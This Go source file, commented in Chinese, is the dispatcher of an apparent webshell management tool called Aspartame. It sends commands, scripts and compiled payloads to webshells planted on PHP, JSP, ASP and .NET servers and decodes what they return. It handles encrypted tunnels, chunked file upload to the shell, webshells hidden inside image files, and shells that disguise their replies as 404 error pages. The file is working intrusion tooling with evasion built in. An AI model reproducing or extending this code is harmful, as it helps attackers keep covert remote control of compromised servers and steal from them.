// Package shell 是 Aspartame 引擎的统一入口，对等 Java service/file/ShellDispatcher.java。
//
// 职责：把一张卡片 + 一段 payload（命令 / 脚本 / C# 源码）变成一次真实的、解码后的往返。
// 它不关心"payload 是文件命令还是系统信息"——那是 fileops/sysinfo 的事。
//
// 分流规则完全由 connection.Resolve(language, encryptor) 决定（单一真源）；
// 隧道协议（ECDH/MAGIC）通过 TunnelDriver 注入（Stage 2B 接入，未注入时返回明确错误）。
package shell

import (
	"context"
	"errors"
	"fmt"
	"net/http"
	"strings"
	"sync"
	"time"
	"unicode/utf8"

	"aspartame/internal/engine/connection"
	"aspartame/internal/engine/encryptor"
	"aspartame/internal/engine/jpsexec"
	"aspartame/internal/engine/proto"
	"aspartame/internal/engine/proto/ashx"
	"aspartame/internal/engine/proto/asmx"
	"aspartame/internal/engine/proto/aspx"
	"aspartame/internal/httpx"
	"aspartame/internal/model"
)

// Response 是一次 shell 往返的结果（对等 Java ShellResponse）。
type Response struct {
	Status  int
	OK      bool
	Body    string // 解码 + trim 后的文本
	RawBody string // 解码后、未 trim 的文本（fileops 等解析器依赖它）
	Headers map[string]string
	Err     error
}

// Failure 构造一个失败响应（对等 Java ShellResponse.FAILURE）。
func Failure(err error) *Response { return &Response{Status: 0, OK: false, Err: err} }

// ErrTunnelNotReady 表示 dispatcher 没被注入隧道驱动（engine.New 创建的引擎会自动注入）。
var ErrTunnelNotReady = errors.New("ECDH/MAGIC 隧道驱动未注入（请用 engine.New 创建的引擎）")

// TunnelDriver 是 ECDH/MAGIC 隧道的抽象（避免 shell 包反向依赖隧道实现）。
type TunnelDriver interface {
	// Execute 用隧道协议执行一段 payload，返回解码后的输出。
	Execute(ctx context.Context, card *model.Card, payload string, timeout time.Duration) (string, error)
	// MultiSess 报告目标壳是否支持多会话（并行上传用；旧壳返回 false）。
	MultiSess(ctx context.Context, card *model.Card) bool
	// BulkUpload 报告目标壳是否支持原生 bulk 上传（U0 注册 + AES-CBC POST）。
	BulkUpload(ctx context.Context, card *model.Card) bool
	// BulkPost 发送一个原生 bulk 分块（query 带 token/part/iv/tg，form 带 d=<base64>）。
	BulkPost(ctx context.Context, card *model.Card, query map[string]string, body []byte, contentType string, timeout time.Duration) (string, error)
	// RawUploadCap 报告目标壳是否支持 U1 原生上传帧（仅 ECDH ASPX 新壳）。
	RawUploadCap(ctx context.Context, card *model.Card) bool
	// RawUploadFrame 发送一段 U1 上传帧（文件字节直接进加密帧，壳端不编译源码）。
	RawUploadFrame(ctx context.Context, card *model.Card, payload []byte, timeout time.Duration) (string, error)
	// RawBulkCap 报告目标壳是否支持 U2 原生分块通道（原始 AES-CBC+HMAC POST）。
	RawBulkCap(ctx context.Context, card *model.Card) bool
	// RawBulk4Cap 报告目标壳是否支持 U4 随机偏移直写（单文件多 lane 并行）。
	RawBulk4Cap(ctx context.Context, card *model.Card) bool
	// RawBulkPost 发送一个 U2 上传分块（带偏移量，不走 ECDH 命令会话，可与命令并发）。
	RawBulkPost(ctx context.Context, card *model.Card, token string, offset int64, body []byte, timeout time.Duration) (string, error)
	// RawBulkCloseCap 报告目标壳是否支持 U3 收尾帧（块间保持 FileStream 打开）。
	RawBulkCloseCap(ctx context.Context, card *model.Card) bool
	// RawBulkClose 发送 U3 收尾帧：壳端 flush + 关闭句柄 + 注销 token，回 OK<tab>最终大小。
	RawBulkClose(ctx context.Context, card *model.Card, token string, timeout time.Duration) (string, error)
	// BulkRegister 发送 bulk 注册帧（'U','2'+token+enc+mac+path+0 明文）：
	// 仅 PHP/JSP 目标（ECDH/MAGIC），壳端在执行 payload 前按前缀拦截注册。
	BulkRegister(ctx context.Context, card *model.Card, payload []byte, timeout time.Duration) (string, error)
}

// Dispatcher 是统一入口（持有 HTTP 客户端、加密器注册表与 RSA 密钥表，可安全并发使用）。
type Dispatcher struct {
	client   *httpx.Client
	registry *encryptor.Registry
	// Tunnel 为 nil 时隧道卡片返回 ErrTunnelNotReady。
	Tunnel TunnelDriver
	// Timeout 是默认读超时（Java HttpUtil.TIMEOUT = 10s）。
	Timeout time.Duration

	rsaMu   sync.RWMutex
	rsaKeys map[string]*encryptor.Key

	// gates 按目标 URL 串行化命令：MAGIC/ECDH/MAGIC_XOR 的会话命令锁只等 1s，
	// 跨面板并发时后来的命令会直接报"正在执行上一条命令"。在 dispatcher 层
	// 排队可以让后一条请求等待前一条完成，而不是返回不完整的结果。
	gates sync.Map // key string -> chan struct{}

	// frames 缓存“脏壳”响应的前后缀长度（见 frame.go）。
	// 键 = URL + 语言 + 加密器 + 代理；只有探活会触发一次校准。
	frames sync.Map // key string -> *frameState
}

// New 创建 dispatcher（client 为 nil 时新建）。
func New(client *httpx.Client) *Dispatcher {
	if client == nil {
		client = httpx.New()
	}
	return &Dispatcher{
		client:   client,
		registry: encryptor.DefaultRegistry,
		Timeout:  httpx.DefaultTimeout,
		rsaKeys:  map[string]*encryptor.Key{},
	}
}

// Registry 暴露加密器注册表（CLI/UI 列协议用）。
func (d *Dispatcher) Registry() *encryptor.Registry { return d.registry }

// SetRSAKey 注册一把可供卡片引用的 RSA 密钥（键是卡片的 rsa_key_id / 密钥名）。
func (d *Dispatcher) SetRSAKey(name string, key *encryptor.Key) {
	d.rsaMu.Lock()
	defer d.rsaMu.Unlock()
	d.rsaKeys[name] = key
}

// RSAKey 取已注册的密钥（不存在返回 nil）。
func (d *Dispatcher) RSAKey(name string) *encryptor.Key {
	d.rsaMu.RLock()
	defer d.rsaMu.RUnlock()
	return d.rsaKeys[name]
}

func (d *Dispatcher) cardGateKey(card *model.Card) string {
	if key := strings.TrimSpace(card.URL); key != "" {
		return key
	}
	if key := strings.TrimSpace(card.Name); key != "" {
		return key
	}
	return "default"
}

// acquireCardGate 按目标 URL 排队；ctx 取消时返回 false。
func (d *Dispatcher) acquireCardGate(ctx context.Context, card *model.Card) (func(), bool) {
	key := d.cardGateKey(card)
	value, _ := d.gates.LoadOrStore(key, make(chan struct{}, 1))
	ch := value.(chan struct{})
	select {
	case ch <- struct{}{}:
		if ctx.Err() != nil {
			<-ch
			return nil, false
		}
		return func() { <-ch }, true
	case <-ctx.Done():
		return nil, false
	}
}

// Execute 执行一段 payload。timeout <= 0 时用默认超时。
func (d *Dispatcher) Execute(ctx context.Context, card *model.Card, payload string, timeout time.Duration) *Response {
	if card == nil {
		return Failure(errors.New("卡片为空"))
	}
	if timeout <= 0 {
		timeout = d.Timeout
	}
	lang := upper(card.Type)
	enc := strings.TrimSpace(card.Encryptor)
	ct := connection.Resolve(lang, enc)

	// 命令闸门只服务于隧道协议：MAGIC/ECDH/MAGIC_XOR 的会话命令同一时刻只能有一条，
	// 后来的请求排队等前一条完成（否则读到不完整结果）。
	// 普通无状态 POST（含 .NET EVAL 的探活/工作目录探测）不排队：
	// 否则一条慢命令（如 systeminfo）会把探活堵在门外直到调用方 context 超时。
	if connection.IsTunnel(ct) {
		release, ok := d.acquireCardGate(ctx, card)
		if !ok {
			return Failure(fmt.Errorf("等待目标命令通道空闲被取消（上一条命令仍在执行）: %w", ctx.Err()))
		}
		defer release()
	}

	if lang == "PHP" {
		payload = releasePHPSession(payload)
	}

	// 1) 隧道协议（ECDH/MAGIC）：绝不落到普通加密器分支
	//    （Java 的历史事故：ECDH 被当成普通加密协议 → 明文 POST → 400 BAD_BODY）
	if connection.IsTunnel(ct) {
		if d.Tunnel == nil {
			return Failure(fmt.Errorf("%w（encryptor=%s）", ErrTunnelNotReady, strings.ToUpper(enc)))
		}
		out, err := d.Tunnel.Execute(ctx, card, payload, timeout)
		if err != nil {
			return Failure(err)
		}
		// 隧道协议解密后得到的是目标端原始字节：中文 Windows 的 GBK 输出
		// 必须在这里转 UTF-8，否则 JSON 序列化后会变成 U+FFFD 乱码。
		out = decodeShellOutput(out)
		return &Response{Status: 200, OK: true, Body: strings.TrimSpace(out), RawBody: out}
	}

	target := d.target(card, timeout)

	// 2) 加密器分支：raw body + encode/decode。
	// JSP 的 none_eval 虽然名字像"不加密"，实际协议是 Base64(Java 字节码)：
	// 客户端必须先编译，否则服务端 defineClass 会拿到 Java 源码直接 ClassFormatError。
	if usesEncryptor(enc) || isJSPLoader(lang, enc) || isDotNetLoader(lang, enc) {
		return d.executeEncoded(ctx, card, target, lang, enc, payload)
	}

	// 3) 无加密器：按连接类型分流
	switch ct {
	case connection.CompileExec:
		switch lang {
		case "ASHX":
			return d.fromHTTPFramed(ctx, card, lang, enc, ashx.SendCode(ctx, target, payload))
		case "ASMX":
			return d.fromHTTPFramed(ctx, card, lang, enc, asmx.SendCode(ctx, target, payload, "None"))
		default: // ASPX
			return d.fromHTTPFramed(ctx, card, lang, enc, aspx.SendCode(ctx, target, payload))
		}

	case connection.SoapEnvelope:
		return d.fromHTTPFramed(ctx, card, lang, enc, asmx.SendCode(ctx, target, payload, "None"))

	case connection.RawPost:
		// ASP / 未知类型：body 直接是脚本源码（卡片 charset）
		return d.fromHTTPFramed(ctx, card, lang, enc, target.PostRawCardCharset(ctx, payload))

	default: // FormPost：参数名就是卡片密码（PHP/JSP 传统模式）
		resp := d.client.PostForm(ctx, card.URL, map[string]string{card.Password: payload}, httpx.Options{
			Headers:         HeadersOf(card),
			Proxy:           ProxyOf(card),
			ResponseCharset: card.Charset,
			ReadTimeout:     timeout,
		})
		return d.fromHTTPFramed(ctx, card, lang, enc, resp)
	}
}

// executeEncoded 走"客户端编码 → raw POST → 客户端解码"路径。
func (d *Dispatcher) executeEncoded(ctx context.Context, card *model.Card, t *proto.Target, lang, enc, payload string) *Response {
	headers := map[string]string{}
	for k, v := range t.Headers {
		headers[k] = v
	}
	for k, v := range d.registry.Headers(lang, enc) {
		headers[k] = v
	}

	// .NET EVAL 的程序集缓存令牌可能因 AppDomain 回收而失效：壳端回
	// NEED_DLL 哨兵时强制补发全量容器并重试一次（对调用方透明）。
	forceFull := false
	for attempt := 0; ; attempt++ {
		opts := t.EncryptorOptions()
		opts.ForceFull = forceFull
		encoded, state, err := d.registry.EncodeRequest(lang, enc, payload, opts)
		if err != nil {
			return Failure(err)
		}

		// ASMX 的传输层永远是 SOAP 信封：编码后的 C# 源码必须放进 <pass>，
		// 不能走通用 raw POST（否则 IIS 当普通 HTTP 处理，Run(pass) 收不到东西）。
		var resp *httpx.Response
		if connection.Resolve(t.Language, enc) == connection.SoapEnvelope {
			soapTarget := *t
			soapTarget.Headers = headers
			resp = asmx.SendEncoded(ctx, &soapTarget, encoded)
		} else {
			// JSP 静态协议的 body 自带编码（Base58/ASCII 是 ASCII，EVAL 是二进制容器），
			// 必须字节直通，不能按卡片 charset 转码。
			reqCharset := t.CardCharset()
			if strings.EqualFold(t.Language, "jsp") {
				reqCharset = "UTF-8"
			}
			resp = t.PostRawCustomCharset(ctx, encoded, reqCharset, headers)
		}
		if resp == nil {
			return Failure(errors.New("空响应"))
		}

		// 静态编码的响应可能是“图片马”文件：PHP/JSP/ASP 把 <?php ... ?> 之外
		// 的字节原样输出在编码数据前后。探活时校准一次前后缀长度，之后每条
		// 请求先裁掉再解码（frame.go）；隧道协议的帧由各自驱动处理。
		raw := resp.Raw
		if connection.Resolve(t.Language, enc) == connection.SoapEnvelope {
			// ASMX 的 SOAP 信封已在 asmx.SendEncoded 里剥掉；用解包后的 Body
			// 做前后缀校准，避免把 SOAP XML 当成壳输出的一部分。
			raw = []byte(resp.Body)
		}
		raw = d.trimFrame(ctx, t.URL, lang, enc, raw, state, card)

		// RSA 的解码状态只对本次调用有效（§8.4：不复现 Java 的全局 lastAesKey/lastIv）
		out, err := d.registry.DecodeResponse(lang, enc, string(raw), state)
		if err != nil {
			return Failure(err)
		}
		// 编码器只还原字节（Base58/XOR/Hex 等），不处理字符集；中文 Windows 的
		// GBK 输出在这里统一转 UTF-8，否则 JSON 序列化会变成 U+FFFD 乱码。
		out = decodeShellOutput(out)
		// 服务端程序集缓存未命中（AppDomain 回收等）：补发全量重试一次。
		if attempt == 0 && !forceFull && strings.Contains(out, jpsexec.NeedDLLMarker) {
			forceFull = true
			continue
		}
		// RawBody 也必须是解码后的文本：fileops/workspace 等解析器用的是 RawBody，
		// 如果这里放 resp.Body（服务端返回的 Base58/ASCII/HEX 编码串），解析器会得到
		// 一堆编码字符，表现为“目录列表为空 / 工作目录获取失败”。
		//
		// 404 也是成功：PHP/JSP 的 Base58/ASCII/XOR 模板会故意 `header("HTTP/1.0 404
		// Not Found")` 伪装成错误页；既然响应已经成功解码，就不能再按 HTTP 2xx 判定失败，
		// 否则文件列表、工作目录、系统信息等只认 OK 的调用方会全部报错。
		ok := resp.OK() || resp.Status == http.StatusNotFound
		return &Response{
			Status:  resp.Status,
			OK:      ok,
			Body:    strings.TrimSpace(out),
			RawBody: out,
			Headers: flatten(resp.Headers),
			Err:     errOf(resp),
		}
	}
}

// target 组装协议上下文。
func (d *Dispatcher) target(card *model.Card, timeout time.Duration) *proto.Target {
	t := &proto.Target{
		URL:       card.URL,
		Client:    d.client,
		Proxy:     ProxyOf(card),
		Headers:   HeadersOf(card),
		Timeout:   timeout,
		Charset:   card.Charset,
		Language:  upper(card.Type),
		Encryptor: card.Encryptor,
		Password:  card.Password,
	}
	if strings.EqualFold(card.Encryptor, "RSA") && card.RSAKeyID != "" {
		t.RSA = d.RSAKey(card.RSAKeyID)
	}
	return t
}

// ---- helpers ----

// releasePHPSession 在 PHP payload 开头释放会话文件锁。
// 很多站点会在公共入口 session_start()：上传/长命令期间 session 锁一直被这次
// webshell 请求占着，同站点其他页面只能排队，表现为“上传时网站打不开”。
// session_write_close() 对没有会话的请求是无害的（@ 抑制警告），且 payload
// 自身不需要再写会话。已经在释放的 payload 不重复添加。
func releasePHPSession(payload string) string {
	if strings.Contains(payload, "session_write_close") {
		return payload
	}
	return "@session_write_close();" + payload
}

// decodeShellOutput 把编码器还原出的原始字节转成 UTF-8。
// 已经是合法 UTF-8 的输出不动；非法字节（中文 Windows 的 GBK/GB18030）走自动探测。
func decodeShellOutput(out string) string {
	if out == "" || utf8.ValidString(out) {
		return out
	}
	return httpx.DecodeBytes([]byte(out), "", "")
}

// fromHTTPFramed 是 fromHTTP 的“脏壳感知”版本：先裁掉响应前后缀，再按卡片
// charset 还原文本。PHP EVAL/INPUT_EVAL、ASP RawPost、旧 FormPost 都会走这里。
func (d *Dispatcher) fromHTTPFramed(ctx context.Context, card *model.Card, lang, enc string, resp *httpx.Response) *Response {
	if resp == nil {
		return Failure(errors.New("空响应"))
	}
	raw := resp.Raw
	if strings.EqualFold(lang, "ASMX") {
		raw = []byte(resp.Body)
	}
	raw = d.trimFrame(ctx, card.URL, lang, enc, raw, nil, card)

	body := string(raw)
	if !utf8.Valid(raw) {
		ct := ""
		if resp.Headers != nil {
			ct = resp.Headers.Get("Content-Type")
		}
		body = httpx.DecodeBytes(raw, card.Charset, ct)
	}
	return &Response{
		Status:  resp.Status,
		OK:      resp.OK(),
		Body:    strings.TrimSpace(body),
		RawBody: body,
		Headers: flatten(resp.Headers),
		Err:     errOf(resp),
	}
}

func fromHTTP(resp *httpx.Response) *Response {
	if resp == nil {
		return Failure(errors.New("空响应"))
	}
	body := resp.Body
	return &Response{
		Status:  resp.Status,
		OK:      resp.OK(),
		Body:    strings.TrimSpace(body),
		RawBody: body,
		Headers: flatten(resp.Headers),
		Err:     errOf(resp),
	}
}

func errOf(resp *httpx.Response) error {
	if resp != nil && resp.Error != "" {
		return errors.New(resp.Error)
	}
	return nil
}

// isJSPLoader 判断是否是 JSP 的"字节码加载器"协议（none_eval）。
func isJSPLoader(lang, enc string) bool {
	if lang != "JSP" {
		return false
	}
	enc = strings.TrimSpace(enc)
	return strings.EqualFold(enc, "none_eval") || strings.EqualFold(enc, "eval")
}

// isDotNetLoader 判断是否是 .NET 的 EVAL 协议：它不发 C# 源码，而是走
// 注册表里的 EVAL codec（无外层编码的 ASEX 表单，等同 Exec）。
func isDotNetLoader(lang, enc string) bool {
	switch lang {
	case "ASPX", "ASHX", "ASMX":
		return strings.EqualFold(strings.TrimSpace(enc), "eval")
	default:
		return false
	}
}

func usesEncryptor(enc string) bool {
	if enc == "" {
		return false
	}
	switch strings.ToLower(enc) {
	case "none", "none_eval", "eval", "input_eval":
		return false
	default:
		return true
	}
}

func upper(s string) string { return strings.ToUpper(strings.TrimSpace(s)) }

func flatten(h http.Header) map[string]string {
	out := make(map[string]string, len(h))
	for k := range h {
		out[k] = h.Get(k)
	}
	return out
}
